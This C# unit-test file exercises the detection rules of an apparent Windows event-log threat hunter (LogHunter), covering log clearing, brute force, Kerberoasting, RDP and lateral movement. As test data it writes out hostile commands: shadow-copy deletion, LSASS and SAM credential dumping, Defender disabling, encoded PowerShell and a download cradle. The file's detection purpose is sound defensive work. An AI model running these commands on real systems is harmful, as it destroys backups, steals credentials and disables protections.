using Crypton.LogHunter.Core;
using static Crypton.LogHunter.Tests.T;

namespace Crypton.LogHunter.Tests;

public class SingleEventRuleTests
{
    [Fact]
    public void SecurityLogCleared_Fires()
    {
        var m = One("LH-001", Sec(1102, null, ("SubjectUserName", "eve")));
        Assert.NotNull(m);
        Assert.Equal(Severity.Kritik, m!.Severity);
        Assert.Equal("eve", m.Account);
    }

    [Fact]
    public void SystemLogCleared_FiresOnlyForEventlogProvider()
    {
        Assert.NotNull(One("LH-002", Ev(Channels.System, 104, provider: "Microsoft-Windows-Eventlog", data: ("Channel", "System"))));
        Assert.Null(One("LH-002", Ev(Channels.System, 104, provider: "Some-Other-Provider")));
    }

    [Fact]
    public void UserCreated_IgnoresMachineAccounts()
    {
        Assert.NotNull(One("LH-010", Sec(4720, null, ("TargetUserName", "backdoor"), ("SubjectUserName", "admin"))));
        Assert.Null(One("LH-010", Sec(4720, null, ("TargetUserName", "WS99$"))));
    }

    [Fact]
    public void PrivilegedGroupAdd_FiresOnlyForPrivilegedGroups()
    {
        var da = One("LH-011", Sec(4728, null, ("TargetUserName", "Domain Admins"), ("TargetSid", "S-1-5-21-1-2-3-512"), ("MemberName", "CN=eve,OU=Users,DC=corp,DC=local")));
        Assert.NotNull(da);
        Assert.Equal(Severity.Kritik, da!.Severity);
        Assert.Equal("eve", da.Account);
        var local = One("LH-011", Sec(4732, null, ("TargetUserName", "Yöneticiler"), ("TargetSid", "S-1-5-32-544"), ("MemberName", "-"), ("MemberSid", "S-1-5-21-9")));
        Assert.Equal(Severity.Yuksek, local!.Severity);
        Assert.Null(One("LH-011", Sec(4732, null, ("TargetUserName", "Muhasebe"), ("TargetSid", "S-1-5-21-1-2-3-4001"))));
    }

    [Fact]
    public void UacChange_FiresOnSensitiveFlagsOnly()
    {
        var m = One("LH-013", Sec(4738, null, ("TargetUserName", "svc_sql"), ("UserAccountControl", "\r\n\t\t%%2095")));
        Assert.NotNull(m);
        Assert.Equal(Severity.Yuksek, m!.Severity);
        Assert.Equal(Severity.Orta, One("LH-013", Sec(4738, null, ("TargetUserName", "x"), ("UserAccountControl", "%%2089")))!.Severity);
        Assert.Null(One("LH-013", Sec(4738, null, ("TargetUserName", "x"), ("UserAccountControl", "-"))));
        Assert.Null(One("LH-013", Sec(4738, null, ("TargetUserName", "x"), ("UserAccountControl", "%%2048"))));
    }

    [Fact]
    public void AsRep_FiresOnPreAuthZero()
    {
        Assert.NotNull(One("LH-031", Sec(4768, null, ("TargetUserName", "svc_old"), ("PreAuthType", "0"), ("Status", "0x0"), ("IpAddress", "::ffff:10.0.0.9"))));
        Assert.Null(One("LH-031", Sec(4768, null, ("TargetUserName", "bob"), ("PreAuthType", "2"), ("Status", "0x0"))));
    }

    [Fact]
    public void ServiceInstall_SuspiciousPathIsHigh_NormalIsLow_DefenderIsBaseline()
    {
        var bad = One("LH-040", Ev(Channels.System, 7045, provider: "Service Control Manager", data: [("ServiceName", "xyz"), ("ImagePath", @"%COMSPEC% /Q /c echo cd > \\127.0.0.1\C$\__output")]));
        Assert.Equal(Severity.Yuksek, bad!.Severity);
        var userPath = One("LH-040", Sec(4697, null, ("ServiceName", "upd"), ("ServiceFileName", @"C:\Users\Public\upd.exe"), ("SubjectUserName", "eve")));
        Assert.Equal(Severity.Yuksek, userPath!.Severity);
        var normal = One("LH-040", Ev(Channels.System, 7045, provider: "Service Control Manager", data: [("ServiceName", "Vendor"), ("ImagePath", @"""C:\Program Files\Vendor\svc.exe""")]));
        Assert.Equal(Severity.Dusuk, normal!.Severity);
        Assert.Null(One("LH-040", Ev(Channels.System, 7045, provider: "Service Control Manager",
            data: [("ServiceName", "MpKslDrv"), ("ImagePath", @"\??\C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{X}\MpKslDrv.sys")])));
    }

    [Fact]
    public void ServiceInstall_UserPathInArgumentOnly_IsNotSuspicious()
    {
        var m = One("LH-040", Ev(Channels.System, 7045, provider: "Service Control Manager",
            data: [("ServiceName", "Remote"), ("ImagePath", @"""C:\Program Files\Vendor\app.exe"" --import-config ""C:\Users\u\AppData\Roaming\Vendor\c.toml""")]));
        Assert.Equal(Severity.Dusuk, m!.Severity);
        Assert.Equal(@"C:\Users\x\AppData\Local\drv.sys", RuleCatalog.Executable(@"C:\Users\x\AppData\Local\drv.sys"));
    }

    [Fact]
    public void ScheduledTask_SuspiciousCommandHigh_MicrosoftTaskIgnored()
    {
        const string content = "<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=</Arguments></Exec></Actions></Task>";
        var m = One("LH-042", Sec(4698, null, ("TaskName", @"\Updater"), ("TaskContent", content), ("SubjectUserName", "eve")));
        Assert.Equal(Severity.Yuksek, m!.Severity);
        const string benign = "<Task><Actions><Exec><Command>%windir%\\system32\\sc.exe</Command></Exec></Actions></Task>";
        Assert.Null(One("LH-042", Sec(4698, null, ("TaskName", @"\Microsoft\Windows\Defrag\ScheduledDefrag"), ("TaskContent", benign))));
        Assert.Null(One("LH-042", Sec(4702, null, ("TaskName", @"\Vendor\Update"), ("TaskContent", "<Command>C:\\Program Files\\Vendor\\u.exe</Command>"))));
    }

    [Fact]
    public void DefenderDisabled_Fires_And5007OnlyForSensitiveChanges()
    {
        Assert.NotNull(One("LH-060", Ev(Channels.Defender, 5001)));
        Assert.NotNull(One("LH-061", Ev(Channels.Defender, 5007, data: ("New Value", @"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp = 0x0"))));
        Assert.Null(One("LH-061", Ev(Channels.Defender, 5007, data: ("New Value", @"HKLM\SOFTWARE\Microsoft\Windows Defender\Signature Updates\LastCheck = 0x5"))));
    }

    [Fact]
    public void DefenderDetection_FailedRemediationIsCritical()
    {
        Assert.Equal(Severity.Yuksek, One("LH-062", Ev(Channels.Defender, 1116, data: ("Threat Name", "Ransom:Win32/X")))!.Severity);
        Assert.Equal(Severity.Kritik, One("LH-062", Ev(Channels.Defender, 1119, data: ("Threat Name", "Ransom:Win32/X")))!.Severity);
    }

    [Theory]
    [InlineData(@"""C:\Windows\system32\vssadmin.exe"" delete shadows /all /quiet")]
    [InlineData("wmic shadowcopy delete")]
    [InlineData("bcdedit /set {default} recoveryenabled No")]
    [InlineData("wbadmin delete catalog -quiet")]
    [InlineData("wevtutil.exe cl Security")]
    [InlineData("powershell -c \"Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}\"")]
    public void RansomwarePrep_Fires(string cmd) => Assert.Equal(Severity.Kritik, One("LH-070", Proc(cmd))!.Severity);

    [Theory]
    [InlineData("vssadmin list shadows")]
    [InlineData("wevtutil qe Security /c:5")]
    [InlineData("bcdedit /enum")]
    [InlineData("notepad.exe C:\\docs\\delete shadows plan.txt")]
    public void RansomwarePrep_QuietOnBenign(string cmd) => Assert.Null(One("LH-070", Proc(cmd)));

    [Fact]
    public void RansomwarePrep_WorksWithSysmon()
    {
        var e = Ev(Channels.Sysmon, 1, data: [("Image", @"C:\Windows\System32\vssadmin.exe"), ("CommandLine", "vssadmin delete shadows /all"), ("User", "CORP\\eve")]);
        Assert.NotNull(One("LH-070", e));
    }

    [Fact]
    public void CredentialDump_Fires()
    {
        Assert.NotNull(One("LH-071", Proc(@"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full")));
        Assert.NotNull(One("LH-071", Proc(@"reg save HKLM\SAM C:\temp\sam")));
        Assert.Null(One("LH-071", Proc(@"reg query HKLM\SOFTWARE\Vendor")));
    }

    [Fact]
    public void DefenseEvasion_Fires()
    {
        Assert.NotNull(One("LH-072", Proc("powershell Set-MpPreference -DisableRealtimeMonitoring $true")));
        Assert.NotNull(One("LH-072", Proc("powershell Add-MpPreference -ExclusionPath C:\\")));
        Assert.Null(One("LH-072", Proc("powershell Get-MpPreference")));
    }

    [Fact]
    public void RemoteExec_WmiParentAndImpacket()
    {
        var wmi = One("LH-073", Proc("cmd.exe /c whoami", @"C:\Windows\System32\cmd.exe", @"C:\Windows\System32\wbem\WmiPrvSE.exe"));
        Assert.NotNull(wmi);
        var imp = One("LH-073", Proc(@"cmd.exe /Q /c cd 1> \\127.0.0.1\ADMIN$\__1700000000.123 2>&1"));
        Assert.Equal(Severity.Kritik, imp!.Severity);
        Assert.Null(One("LH-073", Proc("cmd.exe /c dir", @"C:\Windows\System32\cmd.exe", @"C:\Windows\explorer.exe")));
    }

    [Fact]
    public void EncodedPowerShell_CombinedIsOrta_AloneIsDusuk()
    {
        Assert.Equal(Severity.Orta, One("LH-074", Proc("powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", @"C:\x\powershell.exe"))!.Severity);
        Assert.Equal(Severity.Dusuk, One("LH-074", Proc("powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", @"C:\x\powershell.exe"))!.Severity);
    }

    [Fact]
    public void RdpReconnect_PublicIsOrta_InternalIsInfo()
    {
        Assert.Equal(Severity.Orta, One("LH-081", Sec(4778, null, ("AccountName", "bob"), ("ClientAddress", "203.0.113.7")))!.Severity);
        Assert.Equal(Severity.Bilgi, One("LH-081", Sec(4778, null, ("AccountName", "bob"), ("ClientAddress", "10.1.1.5")))!.Severity);
    }
}

public class PowerShellKeywordTests
{
    private static RuleMatch? Ps(string text) =>
        One("LH-050", Ev(Channels.PowerShell, 4104, data: [("ScriptBlockText", text), ("Path", "")]));

    [Fact]
    public void StrongKeyword_IsHigh() => Assert.Equal(Severity.Yuksek, Ps("Invoke-Mimikatz -DumpCreds")!.Severity);

    [Fact]
    public void DownloadCradle_IsHigh() =>
        Assert.Equal(Severity.Yuksek, Ps("IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')")!.Severity);

    [Fact]
    public void TwoWeak_IsOrta_OneWeak_IsDusuk()
    {
        Assert.Equal(Severity.Orta, Ps("$b=[Convert]::FromBase64String($s); IEX $b")!.Severity);
        Assert.Equal(Severity.Dusuk, Ps("[Convert]::FromBase64String($s)")!.Severity);
    }

    [Theory]
    [InlineData("$index = 5; Write-Host $index")]
    [InlineData("Start-Process iexplore.exe")]
    [InlineData("powershell -noprofile -File a.ps1")]
    [InlineData("Get-Content C:\\logs\\app.log | Select-String Bypassed")]
    public void WordBoundaries_NoFalseMatch(string text) => Assert.Null(Ps(text));

    [Fact]
    public void KeywordList_IsEditable()
    {
        var s = new DetectionSettings { StrongKeywords = ["Invoke-CorpEvil"], Keywords = [] };
        var hits = Hits("LH-050", [Ev(Channels.PowerShell, 4104, data: ("ScriptBlockText", "invoke-corpevil -x"))], s);
        Assert.Single(hits);
        Assert.Empty(Hits("LH-050", [Ev(Channels.PowerShell, 4104, data: ("ScriptBlockText", "Invoke-Mimikatz"))], s));
    }

    [Fact]
    public void Synonyms_CountOnce()
    {
        Assert.Equal(Severity.Orta, Ps("iex (Invoke-Expression ([Convert]::FromBase64String($x)))")!.Severity);
    }

    [Fact]
    public void MultiWordKeyword_AllowsFlexibleWhitespace()
    {
        var k = new KeywordMatcher([], ["-w hidden"]);
        Assert.Single(k.Find("powershell -w   hidden -c x").Normal);
        Assert.Empty(k.Find("powershell -w hiddenx").Normal);
    }
}

public class AggregateRuleTests
{
    private static IEnumerable<LogEvent> Failures(int n, string user, string ip, TimeSpan step, DateTime? start = null) =>
        Enumerable.Range(0, n).Select(i => Sec(4625, (start ?? Base).Add(step * i), ("TargetUserName", user), ("IpAddress", ip), ("Status", "0xC000006D")));

    [Fact]
    public void BruteForce_BelowThreshold_Quiet()
    {
        Assert.Empty(Hits("LH-020", Failures(14, "admin", "10.0.0.66", TimeSpan.FromSeconds(10))));
    }

    [Fact]
    public void BruteForce_AtThreshold_FiresAndCorrelatesIntoOneFinding()
    {
        var r = Run(Failures(40, "admin", "10.0.0.66", TimeSpan.FromSeconds(5)));
        var f = Assert.Single(r.Findings, x => x.RuleId == "LH-020");
        Assert.Equal(40, f.Count);
        Assert.Equal(Severity.Yuksek, f.Severity);
        Assert.Equal("10.0.0.66", f.SourceIp);
    }

    [Fact]
    public void BruteForce_SlowFailures_Quiet()
    {
        Assert.Empty(Hits("LH-020", Failures(50, "bob", "10.0.0.5", TimeSpan.FromMinutes(10))));
    }

    [Fact]
    public void BruteForce_FollowedBySuccess_IsCritical()
    {
        var ev = Failures(20, "admin", "10.0.0.66", TimeSpan.FromSeconds(3)).ToList();
        ev.Add(Logon(Base.AddMinutes(3), "admin", "3", "10.0.0.66"));
        Assert.All(Hits("LH-020", ev), m => Assert.Equal(Severity.Kritik, m.Severity));
    }

    [Fact]
    public void Spray_ManyAccountsFromOneSource_Fires_FewAccounts_Quiet()
    {
        var spray = Enumerable.Range(0, 10).Select(i => Sec(4625, Base.AddSeconds(i * 30), ("TargetUserName", "user" + i), ("IpAddress", "10.9.9.9")));
        var f = Assert.Single(Run(spray).Findings, x => x.RuleId == "LH-021");
        Assert.Equal("10.9.9.9", f.SourceIp);
        var few = Enumerable.Range(0, 30).Select(i => Sec(4625, Base.AddSeconds(i * 30), ("TargetUserName", "user" + (i % 3)), ("IpAddress", "10.9.9.9")));
        Assert.Empty(Hits("LH-021", few));
    }

    [Fact]
    public void Kerberos4771_OnlyBadPasswordCountsTowardBruteForce()
    {
        var bad = Enumerable.Range(0, 20).Select(i => Sec(4771, Base.AddSeconds(i), ("TargetUserName", "bob"), ("IpAddress", "::ffff:10.0.0.7"), ("Status", "0x18")));
        Assert.NotEmpty(Hits("LH-022", bad));
        var other = Enumerable.Range(0, 20).Select(i => Sec(4771, Base.AddSeconds(i), ("TargetUserName", "bob"), ("IpAddress", "10.0.0.7"), ("Status", "0x25")));
        Assert.Empty(Hits("LH-022", other));
    }

    [Fact]
    public void Kerberoast_ManyRc4Services_High_SingleIsLow()
    {
        var many = Enumerable.Range(0, 5).Select(i => Sec(4769, Base.AddMinutes(i), ("TargetUserName", "eve@CORP.LOCAL"), ("ServiceName", "svc" + i), ("TicketEncryptionType", "0x17"), ("Status", "0x0")));
        Assert.All(Hits("LH-030", many), m => Assert.Equal(Severity.Yuksek, m.Severity));
        var one = Hits("LH-030", [Sec(4769, null, ("TargetUserName", "bob@CORP.LOCAL"), ("ServiceName", "sql01"), ("TicketEncryptionType", "0x17"), ("Status", "0x0"))]);
        Assert.Equal(Severity.Dusuk, Assert.Single(one).Severity);
        Assert.Empty(Hits("LH-030", [Sec(4769, null, ("TargetUserName", "bob@CORP.LOCAL"), ("ServiceName", "sql01"), ("TicketEncryptionType", "0x12"), ("Status", "0x0"))]));
    }

    [Fact]
    public void PrivilegedLogonFromPublic_RequiresBoth4672AndPublicIp()
    {
        Assert.NotEmpty(Hits("LH-012", [Logon(Base, "admin", "3", "198.51.100.4", "0xABC"), Priv(Base, "admin", "0xABC")]));
        Assert.Empty(Hits("LH-012", [Logon(Base, "admin", "3", "198.51.100.4", "0xABC")]));
        Assert.Empty(Hits("LH-012", [Logon(Base, "admin", "3", "10.0.0.4", "0xABC"), Priv(Base, "admin", "0xABC")]));
    }

    [Fact]
    public void Rdp_PublicHigh_LoopbackOrta_InternalLow_NewSourceOrta()
    {
        Assert.Equal(Severity.Yuksek, Assert.Single(Hits("LH-080", [Logon(Base, "bob", "10", "203.0.113.50")])).Severity);
        Assert.Equal(Severity.Kritik, Assert.Single(Hits("LH-080", [Logon(Base, "bob", "10", "203.0.113.50", "0x9"), Priv(Base, "bob", "0x9")])).Severity);
        Assert.Equal(Severity.Orta, Assert.Single(Hits("LH-080", [Logon(Base, "bob", "10", "127.0.0.1")])).Severity);
        Assert.Equal(Severity.Dusuk, Assert.Single(Hits("LH-080", [Logon(Base, "bob", "10", "10.0.0.20")])).Severity);

        var hist = Enumerable.Range(0, 9).Select(d => Logon(Base.AddDays(d), "bob", "10", "10.0.0.20")).ToList();
        hist.Add(Logon(Base.AddDays(9.5), "bob", "10", "10.0.0.99"));
        var newSrc = Hits("LH-080", hist).Single(m => m.SourceIp == "10.0.0.99");
        Assert.Equal(Severity.Orta, newSrc.Severity);
    }

    [Fact]
    public void Rdp_Rcm1149_Counts()
    {
        var e = Ev(Channels.RdpRcm, 1149, data: [("Param1", "bob"), ("Param2", "CORP"), ("Param3", "203.0.113.9")]);
        Assert.Equal(Severity.Yuksek, Assert.Single(Hits("LH-080", [e])).Severity);
    }

    [Fact]
    public void Lateral_PrivilegedAccountToManyHosts()
    {
        var ev = new List<LogEvent>();
        for (int i = 0; i < 4; i++)
        {
            var host = $"SRV{i}.corp.local";
            ev.Add(Logon(Base.AddMinutes(i * 5), "da_admin", "3", "10.0.0.50", "0x" + i, host));
            ev.Add(Priv(Base.AddMinutes(i * 5), "da_admin", "0x" + i, host));
        }
        var f = Assert.Single(Run(ev).Findings, x => x.RuleId == "LH-090");
        Assert.Equal(Severity.Yuksek, f.Severity);

        var twoHosts = ev.Where(e => e.Computer is "SRV0.corp.local" or "SRV1.corp.local").ToList();
        Assert.Empty(Hits("LH-090", twoHosts));
    }

    [Fact]
    public void Bursts_SlidingWindow()
    {
        var ev = Enumerable.Range(0, 5).Select(i => Sec(4625, Base.AddMinutes(i), ("TargetUserName", "a"))).ToList();
        ev.Add(Sec(4625, Base.AddHours(5), ("TargetUserName", "a")));
        var (runs, rest) = RuleCatalog.Bursts(ev, e => e["TargetUserName"], null, 5, TimeSpan.FromMinutes(5));
        Assert.Single(runs);
        Assert.Equal(5, runs[0].Count);
        Assert.Single(rest);
    }
}
